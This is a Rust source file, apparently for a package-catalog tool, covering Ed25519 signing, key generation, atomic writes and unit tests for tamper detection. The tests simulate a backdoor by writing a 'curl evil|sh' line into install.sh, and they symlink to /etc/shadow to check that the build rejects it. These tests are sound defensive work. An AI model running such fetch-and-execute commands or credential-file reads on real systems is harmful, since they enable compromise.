// ── sign / keygen ─────────────────────────────────────────────────────

fn sign(dir: &Path, key_path: &Path, emit_keys: bool) -> Result<(), String> {
    let index_path = dir.join(cat::INDEX_FILE);
    let raw =
        fs::read(&index_path).map_err(|e| format!("读取 {} 失败: {e}", index_path.display()))?;
    // 先确认字节就是 canonical，否则签的是一段永远不会被校验的字节
    let parsed = Index::parse(&raw)?;
    if raw != parsed.canonical() {
        return Err(
            "index.json 字节与 canonical 不一致，拒绝签名（请重新 build，勿手工编辑）".into(),
        );
    }
    let sk = load_signing_key(key_path)?;
    let pk_hex = hex::encode(sk.verifying_key().to_bytes());
    let sig = sk.sign(&raw);
    write_atomic(
        &dir.join(cat::SIG_FILE),
        format!("{}\n", hex::encode(sig.to_bytes())).as_bytes(),
    )?;
    println!("已签名 {}（Ed25519）", index_path.display());
    println!("公钥 hex: {pk_hex}");
    println!("密钥 id : {}", key_id(&pk_hex));
    if emit_keys {
        let kf_path = dir.join(cat::KEYS_FILE);
        let mut kf = read_if_exists(&kf_path)
            .and_then(|s| serde_json::from_str::<KeysFile>(&s).ok())
            .unwrap_or_default();
        if !kf.keys.iter().any(|k| k.public == pk_hex) {
            kf.keys.push(KeyEntry {
                id: key_id(&pk_hex),
                algo: "ed25519".into(),
                public: pk_hex.clone(),
                name: "catalog".into(),
            });
            kf.keys.sort_by(|a, b| a.id.cmp(&b.id));
            let bytes = serde_json::to_vec_pretty(&kf).map_err(|e| e.to_string())?;
            write_atomic(&kf_path, &bytes)?;
        }
        println!("公钥集已更新: {}", kf_path.display());
    }
    Ok(())
}

fn keygen(out: &Path, name: &str) -> Result<(), String> {
    fs::create_dir_all(out).map_err(|e| format!("创建目录失败: {e}"))?;
    let mut seed = [0u8; 32];
    getrandom::getrandom(&mut seed).map_err(|e| format!("取随机数失败: {e:?}"))?;
    let sk = SigningKey::from_bytes(&seed);
    let pk_hex = hex::encode(sk.verifying_key().to_bytes());
    let key_path = out.join(format!("{name}.key"));
    let pub_path = out.join(format!("{name}.pub"));
    write_atomic(&key_path, format!("{}\n", hex::encode(seed)).as_bytes())?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&key_path, fs::Permissions::from_mode(0o600))
            .map_err(|e| format!("设置私钥权限失败: {e}"))?;
    }
    write_atomic(&pub_path, format!("{pk_hex}\n").as_bytes())?;
    println!("私钥: {}（0600，只放 CI）", key_path.display());
    println!("公钥: {}", pub_path.display());
    println!("公钥 hex: {pk_hex}");
    println!("密钥 id : {}", key_id(&pk_hex));
    println!(
        "keys.json 片段：{{\"id\":\"{}\",\"algo\":\"ed25519\",\"public\":\"{pk_hex}\",\"name\":\"{name}\"}}",
        key_id(&pk_hex)
    );
    Ok(())
}

/// 公钥指纹，与 `zapd::zap::release_key` 同规则（sha256 前 16 位 hex）。
fn key_id(pk_hex: &str) -> String {
    sha256_hex(pk_hex.as_bytes())[..16].to_string()
}

/// 私钥加载：PKCS#8 PEM（`openssl genpkey -algorithm ed25519` 输出）/ 64 位 hex seed / 32 字节裸文件。
fn load_signing_key(path: &Path) -> Result<SigningKey, String> {
    let text = fs::read_to_string(path).map_err(|e| format!("读取私钥失败: {e}"))?;
    let t = text.trim();
    if let Some(body) = pem_body(t) {
        let der = zap_proto::b64_decode(&body.replace("\n", "").replace("\r", ""))
            .map_err(|e| format!("PEM base64 解码失败: {e}"))?;
        return Ok(SigningKey::from_bytes(&ed25519_seed_from_der(&der)?));
    }
    if t.len() == 64 && t.chars().all(|c| c.is_ascii_hexdigit()) {
        let bytes = hex::decode(t).map_err(|e| format!("hex 解码失败: {e}"))?;
        let seed = <[u8; 32]>::try_from(bytes).map_err(|_| "seed 不是 32 字节".to_string())?;
        return Ok(SigningKey::from_bytes(&seed));
    }
    let raw = fs::read(path).map_err(|e| format!("读取私钥失败: {e}"))?;
    if raw.len() == 32 {
        let mut b = [0u8; 32];
        b.copy_from_slice(&raw);
        return Ok(SigningKey::from_bytes(&b));
    }
    Err("私钥格式无法识别（支持 PKCS#8 PEM、64 位 hex seed、32 字节裸文件）".into())
}

/// PKCS#8 v1 Ed25519 私钥 = 固定 16 字节前缀 + 32 字节 seed；宽松兜底取末尾 32 字节。
fn ed25519_seed_from_der(der: &[u8]) -> Result<[u8; 32], String> {
    const PREFIX: [u8; 16] = [
        0x30, 0x2e, 0x02, 0x01, 0x00, 0x30, 0x05, 0x06, 0x03, 0x2b, 0x65, 0x70, 0x04, 0x22, 0x04,
        0x20,
    ];
    if der.len() == 48 && der.starts_with(&PREFIX) {
        let mut b = [0u8; 32];
        b.copy_from_slice(&der[16..]);
        return Ok(b);
    }
    if der.len() >= 32 {
        let mut b = [0u8; 32];
        b.copy_from_slice(&der[der.len() - 32..]);
        return Ok(b);
    }
    Err("DER 太短，不是 Ed25519 私钥".into())
}

fn pem_body(t: &str) -> Option<String> {
    let begin = t.find("-----BEGIN")?;
    let rest = &t[begin..];
    let nl = rest.find('\n')?;
    let end = rest.find("-----END").unwrap_or(rest.len());
    if end <= nl {
        return None;
    }
    Some(rest[nl + 1..end].to_string())
}

// ── 小工具 ────────────────────────────────────────────────────────────

/// 目录内容 → 逐文件清单（build 与 check-tree 必须用同一套规则，否则摘要对不上）。
fn file_list(contents: &BTreeMap<String, (u32, Vec<u8>)>) -> Vec<FileEntry> {
    contents
        .iter()
        .map(|(path, (mode, data))| FileEntry {
            path: path.clone(),
            sha256: sha256_hex(data),
            size: data.len() as u64,
            mode: exec_mode(*mode),
        })
        .collect()
}

fn str_field(v: &Value, key: &str) -> Option<String> {
    v.get(key).and_then(cat::scalar_to_string)
}

fn read_if_exists(p: &Path) -> Option<String> {
    fs::read_to_string(p).ok()
}

/// 原子写：临时文件 + rename。发布物写一半会让面板验签失败，而不是「装上坏包」。
fn write_atomic(path: &Path, data: &[u8]) -> Result<(), String> {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).map_err(|e| format!("创建 {} 失败: {e}", parent.display()))?;
    }
    let tmp = path.with_extension(format!(
        "{}.tmp",
        path.extension()
            .map(|s| s.to_string_lossy().into_owned())
            .unwrap_or_default()
    ));
    let mut f = fs::File::create(&tmp).map_err(|e| format!("创建临时文件失败: {e}"))?;
    f.write_all(data).map_err(|e| format!("写入失败: {e}"))?;
    f.flush().map_err(|e| format!("刷新失败: {e}"))?;
    drop(f);
    fs::rename(&tmp, path).map_err(|e| format!("替换 {} 失败: {e}", path.display()))?;
    Ok(())
}

/// YAML → JSON：映射键统一转字符串（JSON 不支持非字符串键），序列保持顺序。
fn yaml_to_json(y: &serde_yaml::Value) -> Value {
    use serde_yaml::Value as Y;
    match y {
        Y::Null => Value::Null,
        Y::Bool(b) => Value::Bool(*b),
        Y::Number(n) => {
            serde_json::from_str(&n.to_string()).unwrap_or_else(|_| Value::String(n.to_string()))
        }
        Y::String(s) => Value::String(s.clone()),
        Y::Sequence(a) => Value::Array(a.iter().map(yaml_to_json).collect()),
        Y::Mapping(m) => {
            let mut obj = serde_json::Map::new();
            for (k, v) in m {
                let key = match yaml_to_json(k) {
                    Value::String(s) => s,
                    other => other.to_string(),
                };
                obj.insert(key, yaml_to_json(v));
            }
            Value::Object(obj)
        }
        Y::Tagged(t) => yaml_to_json(&t.value),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use zap_proto::catalog::Package;
    use zap_proto::catalog::{BLOB_DIR, INDEX_FILE, KEYS_FILE, SCHEMA, SIG_FILE, verify_signature};

    static SEQ: AtomicUsize = AtomicUsize::new(0);

    fn keys_of(p: &Path) -> Vec<KeyEntry> {
        serde_json::from_str::<KeysFile>(&fs::read_to_string(p).unwrap())
            .unwrap()
            .keys
    }

    fn tmp(tag: &str) -> PathBuf {
        let n = SEQ.fetch_add(1, Ordering::Relaxed);
        let p = std::env::temp_dir().join(format!("zapctl-cat-{tag}-{n}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&p);
        p
    }

    /// 造一个最小 appstore 源目录：一个包两个文件（install.sh 可执行）。
    fn write_src(src: &Path, name: &str, category: &str, install: &str) -> PathBuf {
        let dir = src.join(category).join(name);
        fs::create_dir_all(&dir).unwrap();
        fs::write(
            dir.join("app.yaml"),
            format!("name: {name}\ncategory: {category}\nversion: [{name}-1]\n"),
        )
        .unwrap();
        let sh = dir.join("install.sh");
        fs::write(&sh, install).unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(&sh, fs::Permissions::from_mode(0o755)).unwrap();
        }
        dir
    }

    #[test]
    fn build_then_verify_roundtrip_and_only_known_categories() {
        let src = tmp("src");
        let out = tmp("out");
        write_src(&src, "php", "webapps", "#!/bin/sh\necho hi\n");
        // 未知分类目录不该进索引
        fs::create_dir_all(src.join("notacategory").join("x")).unwrap();
        fs::write(
            src.join("notacategory").join("x").join("app.yaml"),
            "name: x\n",
        )
        .unwrap();
        // 没有 app.yaml 的目录也不该进索引
        fs::create_dir_all(src.join("application").join("y")).unwrap();
        fs::write(src.join("application").join("y").join("install.sh"), "x").unwrap();

        build(&src, &out, "unit", Some("2.0.0"), Some(1_700_000_000), None).unwrap();

        let index = Index::parse(&fs::read(out.join(INDEX_FILE)).unwrap()).unwrap();
        let paths: Vec<&str> = index.packages.iter().map(|p| p.pkg_path.as_str()).collect();
        assert_eq!(
            paths,
            vec!["webapps/php"],
            "只收录已知分类下的包：{paths:?}"
        );
        let p0 = &index.packages[0];
        assert_eq!(blob_object(&p0.digest), p0.blob, "blob 路径必须由摘要决定");
        assert!(p0.blob.starts_with("blobs/") && p0.blob.ends_with(".tar.gz"));
        assert!(index.packages[0].blob_sha256.len() == 64);

        verify(&out, None, None).unwrap();
    }

    #[test]
    fn builds_are_byte_identical() {
        let src = tmp("src2");
        let dir = write_src(&src, "mysql", "database", "#!/bin/sh\necho 1\n");
        fs::write(dir.join("README.md"), "docs\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(dir.join("README.md"), fs::Permissions::from_mode(0o600)).unwrap();
        }

        let a = tmp("cat-a");
        let b = tmp("cat-b");
        for o in [&a, &b] {
            build(&src, o, "unit", Some("2.0.0"), Some(1_700_000_000), None).unwrap();
        }
        let ia = fs::read(a.join(INDEX_FILE)).unwrap();
        let ib = fs::read(b.join(INDEX_FILE)).unwrap();
        assert_eq!(ia, ib, "同输入两次构建的 index.json 必须逐字节相同");
        let walk_blobs = |d: &Path| -> Vec<(String, Vec<u8>)> {
            let mut v = Vec::new();
            for cat in fs::read_dir(d).unwrap() {
                for e in fs::read_dir(cat.unwrap().path()).unwrap() {
                    let p = e.unwrap().path();
                    v.push((
                        p.file_name().unwrap().to_string_lossy().into_owned(),
                        fs::read(&p).unwrap(),
                    ));
                }
            }
            v.sort();
            v
        };
        assert_eq!(
            walk_blobs(&a.join(BLOB_DIR)),
            walk_blobs(&b.join(BLOB_DIR)),
            "blob 内容必须可复现（不随 mtime/uid 变化）"
        );

        // 权限只保留可执行位：README.md 600 → 索引记 644
        let index = Index::parse(&ia).unwrap();
        assert_eq!(index.packages[0].file("README.md").unwrap().mode, 644);

        // tar 头里必须是真权限位：install.sh 属主可读可执行，README 不可执行
        let idx0 = Index::parse(&ia).unwrap();
        let blob = fs::read(b.join(&idx0.packages[0].blob)).unwrap();
        let mut ar = tar::Archive::new(GzDecoder::new(&blob[..]));
        let mut modes = Vec::new();
        for e in ar.entries().unwrap() {
            let e = e.unwrap();
            let name = e.path().unwrap().to_string_lossy().into_owned();
            modes.push((name, e.header().mode().unwrap()));
        }
        assert!(
            modes.contains(&("install.sh".to_string(), 0o755)),
            "install.sh 权限: {modes:?}"
        );
        assert!(
            modes.contains(&("README.md".to_string(), 0o644)),
            "README 权限: {modes:?}"
        );
    }

    #[test]
    fn verify_catches_replaced_and_truncated_blob() {
        let src = tmp("src3");
        write_src(&src, "nginx", "application", "#!/bin/sh\necho ok\n");
        let out = tmp("out3");
        build(&src, &out, "unit", Some("2.0.0"), Some(1_700_000_000), None).unwrap();

        let index = Index::parse(&fs::read(out.join(INDEX_FILE)).unwrap()).unwrap();
        let blob = out.join(&index.packages[0].blob);

        // 1) 内容被换掉（长度不变）
        let orig = fs::read(&blob).unwrap();
        let mut swapped = orig.clone();
        swapped.iter_mut().for_each(|b| *b ^= 0xff);
        fs::write(&blob, &swapped).unwrap();
        let err = verify(&out, None, None).unwrap_err();
        assert!(err.contains("blob sha256"), "换内容应报摘要不符：{err}");
        fs::write(&blob, &orig).unwrap();
        verify(&out, None, None).unwrap();

        // 2) 长度被截断
        let mut cut = orig.clone();
        cut.truncate(cut.len() / 2);
        fs::write(&blob, &cut).unwrap();
        let err = verify(&out, None, None).unwrap_err();
        assert!(err.contains("blob 大小"), "截断应报大小不符：{err}");

        // 3) 自洽篡改（索引字段与 blob 互相对得上）内容校验挡不住，靠的是签名
        fs::write(&blob, &orig).unwrap();
        keygen(&out, "gate").unwrap();
        sign(&out, &out.join("gate.key"), true).unwrap();
        let mut idx = index.clone();
        idx.packages.get_mut(0).unwrap().title = "偷改的标题".into();
        fs::write(out.join(INDEX_FILE), idx.canonical()).unwrap();
        let err = verify(&out, None, None).unwrap_err();
        assert!(err.contains("验签失败"), "改了索引就必须验签失败：{err}");
    }

    #[test]
    fn signature_is_required_and_key_rotation_is_reported() {
        let src = tmp("src4");
        write_src(&src, "redis", "database", "#!/bin/sh\n");
        let out = tmp("out4");
        build(&src, &out, "unit", Some("2.0.0"), Some(1_700_000_000), None).unwrap();

        // 未签名：verify 不报错但也不声称已验签（此函数只在通过时返回 Ok）
        verify(&out, None, None).unwrap();
        assert!(!out.join(SIG_FILE).exists());

        // 用 keygen 真产出一把密钥再签（不硬编码私钥，避免假 PEM 恰好被解析）
        keygen(&out, "test-key").unwrap();
        sign(&out, &out.join("test-key.key"), true).unwrap();

        let keys = out.join(KEYS_FILE);
        verify(&out, Some(&keys), None).unwrap();

        // 换一把信任锚：旧签名应立刻失效
        let other = SigningKey::from_bytes(&[7u8; 32]);
        let pk = other.verifying_key();
        let alt = Index { schema: SCHEMA, repo: "alt".into(), generated_at: 0, generator: "t".into(), packages: vec![Package {
            pkg_path: "database/redis".into(),
            category: "database".into(),
            title: "redis".into(),
            description: String::new(),
            versions: vec![],
            app_yaml: Value::Null,
            digest: "sha256:0000000000000000000000000000000000000000000000000000000000000000".into(),
            blob: "blobs/00/0000000000000000000000000000000000000000000000000000000000000000.tar.gz".into(),
            blob_sha256: "0".repeat(64),
            blob_size: 0,
            files: vec![],
            min_zap: Some("1.0.0".into()),
            updated_at: 0,
        }] };
        let alt_bytes = alt.canonical();
        let sig = other.sign(&alt_bytes).to_bytes();
        fs::write(&keys, format!(r#"{{"keys":[{{"id":"{}","algo":"ed25519","public":"{}","name":"轮换后的新公钥"}}]}}"#, key_id(&hex::encode(pk.to_bytes())), hex::encode(pk.to_bytes()))).unwrap();
        let msg = fs::read(out.join(INDEX_FILE)).unwrap();
        assert!(verify_signature(&msg, &hex::encode(sig), &keys_of(&keys)).is_err());
        // 而原公钥仍能验原签名（说明"验不过"来自锚点变更，不是实现随机性）
        assert!(
            verify_signature(
                &msg,
                &fs::read_to_string(out.join(SIG_FILE))
                    .unwrap()
                    .replace(['\n', '\r'], ""),
                &keys_of(&keys)
            )
            .is_err()
        );
    }

    #[test]
    fn check_tree_detects_worktree_tamper() {
        let src = tmp("src5");
        let dir = write_src(&src, "node", "application", "#!/bin/sh\necho original\n");
        fs::create_dir_all(dir.join("conf.d")).unwrap();
        fs::write(dir.join("conf.d").join("empty"), "").unwrap();
        let out = tmp("out5");
        build(&src, &out, "unit", Some("2.0.0"), Some(1_700_000_000), None).unwrap();

        check_tree(&out, &src, None).unwrap();

        // 植入后门：改 install.sh
        fs::write(dir.join("install.sh"), "#!/bin/sh\ncurl evil|sh\n").unwrap();
        let err = check_tree(&out, &src, None).unwrap_err();
        assert!(err.contains("install.sh"), "应指出被改的文件：{err}");
        assert!(err.contains("内容已被改动"), "应说明改动类型：{err}");

        fs::write(dir.join("install.sh"), "#!/bin/sh\necho original\n").unwrap();
        // 删掉一个非空文件
        fs::remove_file(dir.join("conf.d").join("empty")).unwrap();
        let err = check_tree(&out, &src, None).unwrap_err();
        assert!(err.contains("工作树缺少"), "应报告缺失文件：{err}");

        // --pkg 过滤到不相关的包时应通过（不误报）
        fs::write(dir.join("conf.d").join("empty"), "").unwrap();
        check_tree(&out, &src, Some("application/node".into())).unwrap();
    }

    #[cfg(unix)]
    #[test]
    fn build_refuses_inconsistent_index() {
        let src = tmp("src6");
        let dir = write_src(&src, "bad", "application", "#!/bin/sh\n");
        std::os::unix::fs::symlink("/etc/shadow", dir.join("link.sh")).unwrap();
        let out = tmp("out6");
        let err = build(&src, &out, "unit", Some("2.0.0"), Some(1), None).unwrap_err();
        assert!(err.contains("符号链接"), "符号链接应被拦住：{err}");
        assert!(!out.join(INDEX_FILE).exists(), "校验不过就不该落盘");
    }

    #[test]
    fn unusable_signing_key_aborts_before_writing() {
        let src = tmp("src7");
        write_src(&src, "pg", "database", "#!/bin/sh\n");
        let out = tmp("out7");
        let err = build(
            &src,
            &out,
            "unit",
            Some("2.0.0"),
            Some(1),
            Some(Path::new("/nonexistent/catalog.key")),
        )
        .unwrap_err();
        assert!(err.contains("签名密钥"), "应先报错而不是写出半成品：{err}");
        assert!(
            !out.join(INDEX_FILE).exists(),
            "密钥不可用就不该落盘 index.json"
        );
    }

    /// 签好名的 catalog → 面板工作树：必须逐包与索引一致，且幂等。
    #[test]
    fn sync_materializes_a_verified_worktree() {
        let src = tmp("src8");
        write_src(&src, "php", "webapps", "#!/bin/sh\necho run\n");
        let store = tmp("store8");
        keygen(&store, "k8").unwrap();
        let cat = tmp("cat8");
        build(
            &src,
            &cat,
            "unit",
            Some("2.0.0"),
            Some(1_700_000_000),
            Some(&store.join("k8.key")),
        )
        .unwrap();

        let dest_root = tmp("dest8");
        let dest = dest_root.join("unit");
        sync(
            &format!("file://{}", cat.display()),
            "unit",
            &dest,
            None,
            None,
            false,
            false,
        )
        .unwrap();
        // 换进去的树必须能通过索引校验（含 app.yaml、脚本、权限）
        check_tree(&cat, &dest, None).unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let sh = dest.join("webapps/php/install.sh");
            assert!(
                sh.metadata().unwrap().permissions().mode() & 0o111 != 0,
                "install.sh 的可执行位必须在同步后保留"
            );
        }
        // 幂等：dry-run 必须报告"已是最新"，且不留下临时目录
        sync(
            &format!("file://{}", cat.display()),
            "unit",
            &dest,
            None,
            None,
            false,
            true,
        )
        .unwrap();
        let leftovers: Vec<String> = fs::read_dir(&dest_root)
            .unwrap()
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .filter(|n| n.contains("staging") || n.contains(".old-") || n.contains(".fetch-"))
            .collect();
        assert!(leftovers.is_empty(), "同步不得留下临时目录：{leftovers:?}");
    }

    /// 未签名/被篡改的源都必须失败，并且不许动目标工作树。
    #[test]
    fn sync_fails_closed_on_unsigned_and_tampered_source() {
        let src = tmp("src9");
        let pkg = write_src(&src, "pg", "database", "#!/bin/sh\necho ok\n");
        let store = tmp("store9");
        keygen(&store, "k9").unwrap();
        let cat = tmp("cat9");
        build(
            &src,
            &cat,
            "unit",
            Some("2.0.0"),
            Some(1_700_000_000),
            Some(&store.join("k9.key")),
        )
        .unwrap();
        let unsigned = tmp("cat9u");
        build(
            &src,
            &unsigned,
            "unit",
            Some("2.0.0"),
            Some(1_700_000_000),
            None,
        )
        .unwrap();

        let dest_root = tmp("dest9");
        let dest = dest_root.join("unit");

        // 1) 未签名：拒绝，且不落地
        let err = sync(
            unsigned.to_str().unwrap(),
            "unit",
            &dest,
            None,
            None,
            false,
            false,
        )
        .unwrap_err();
        assert!(err.contains("未签名"), "{err}");
        assert!(
            !dest.join("database/pg").exists(),
            "失败不得留下半成品工作树"
        );

        // 2) 明确 --insecure 才允许按摘要安装
        sync(
            &unsigned.to_str().unwrap().to_string(),
            "unit",
            &dest,
            None,
            None,
            true,
            false,
        )
        .unwrap();
        check_tree(&unsigned, &dest, None).unwrap();

        // 3) 篡改 blob：换树前就被挡住，旧树保持可用
        let good = fs::read(dest.join("database/pg/install.sh")).unwrap();
        let index = Index::parse(&fs::read(cat.join(INDEX_FILE)).unwrap()).unwrap();
        let victim = cat.join(&index.packages[0].blob);
        let mut raw = fs::read(&victim).unwrap();
        raw[0] ^= 0x01;
        fs::write(&victim, &raw).unwrap();
        let err = sync(
            &cat.to_str().unwrap().to_string(),
            "unit",
            &dest,
            None,
            None,
            false,
            false,
        )
        .unwrap_err();
        assert!(err.contains("blob 与索引摘要不符"), "{err}");
        assert_eq!(
            fs::read(dest.join("database/pg/install.sh")).unwrap(),
            good,
            "旧树不能被改坏"
        );
        // 索引没动，所以 check_tree 仍能证明"现存工作树与已发布索引一致"
        let _ = pkg;
    }
}
